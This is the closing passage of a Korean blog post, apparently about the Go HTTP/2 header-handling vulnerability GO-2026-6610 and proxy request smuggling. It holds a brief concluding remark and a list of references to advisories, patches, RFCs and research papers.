이 조합이 “내 서비스는 HTTP/2를 직접 안 쓴다”는 식의 착시를 구조적으로 깨고, 프록시 경계가 다시 무너지는 것을 테스트 단계에서 잡아주는 쪽으로 수렴합니다.

## 참고 자료

- [GO-2026-6610: Go Vulnerability Database 리포트](https://pkg.go.dev/vuln/GO-2026-6610)
- [GO-2026-6610: vuln.go.dev JSON](https://vuln.go.dev/ID/GO-2026-6610.json)
- [Go issue #81115: transport accepts multiple Content-Length headers](https://github.com/golang/go/issues/81115)
- [Go stdlib 패치 커밋 diff: net/http/internal/http2: delete malformed framing-related headers](https://go.googlesource.com/go/+/ffc306b4173126b96ca95c50b042fbdf6425867b%5E!/)
- [x/net 패치 커밋: http2: delete malformed framing-related headers](https://go.googlesource.com/net/+/28247830e9fb37184c6be718f483a0c7d0949022)
- [Go 보안 공지: Go 1.27.2 and Go 1.26.9 are released (2026-10-08)](https://groups.google.com/g/golang-dev/c/DaXYwdKVkRA)
- [oss-sec 아카이브: Vulnerabilities in golang.org/x/net (v0.60.0 태깅)](https://seclists.org/oss-sec/2026/q4/102)
- [Go Release History](https://go.dev/doc/devel/release)
- [RFC 9113: HTTP/2](https://www.rfc-editor.org/rfc/rfc9113.pdf)
- [RFC 9112: HTTP/1.1](https://www.rfc-editor.org/rfc/rfc9112.pdf)
- [FRAMESHIFTER 논문: HTTP/2-to-HTTP/1 Conversion Anomalies](https://www.usenix.org/system/files/sec22-jabiyev.pdf)
- [PortSwigger 연구 자료: HTTP/2 관련 smuggling 배경](https://portswigger.net/kb/papers/rfekn2uv/http2whitepaper.pdf)
- [Apache httpd 2.4.69: HTTP/2 패치가 프록시 체인에 미치는 영향](https://daewooki.github.io/posts/apache-httpd-2469-proxy-chain-security/)
- [Tomcat 10.1 HTTP/2 mix-up 취약점 대응 런북](https://daewooki.github.io/posts/tomcat-http2-response-mixup-runbook/)
- [Caddy 2.11.9: reverse_proxy 기본값 변화 안전 배포](https://daewooki.github.io/posts/caddy-reverse-proxy-defaults-safe-rollout/)

[^1]: <https://vuln.go.dev/ID/GO-2026-6610.json>
[^2]: <https://pkg.go.dev/vuln/GO-2026-6610>
[^3]: <https://groups.google.com/g/golang-dev/c/DaXYwdKVkRA>

<!-- Google tag (gtag.js) -->
<script async src="https://www.googletagmanager.com/gtag/js?id=G-7990TVG7C7"></script>
<script>
  window.dataLayer = window.dataLayer || [];
  function gtag(){dataLayer.push(arguments);}
  gtag('js', new Date());

  gtag('config', 'G-7990TVG7C7');
</script>
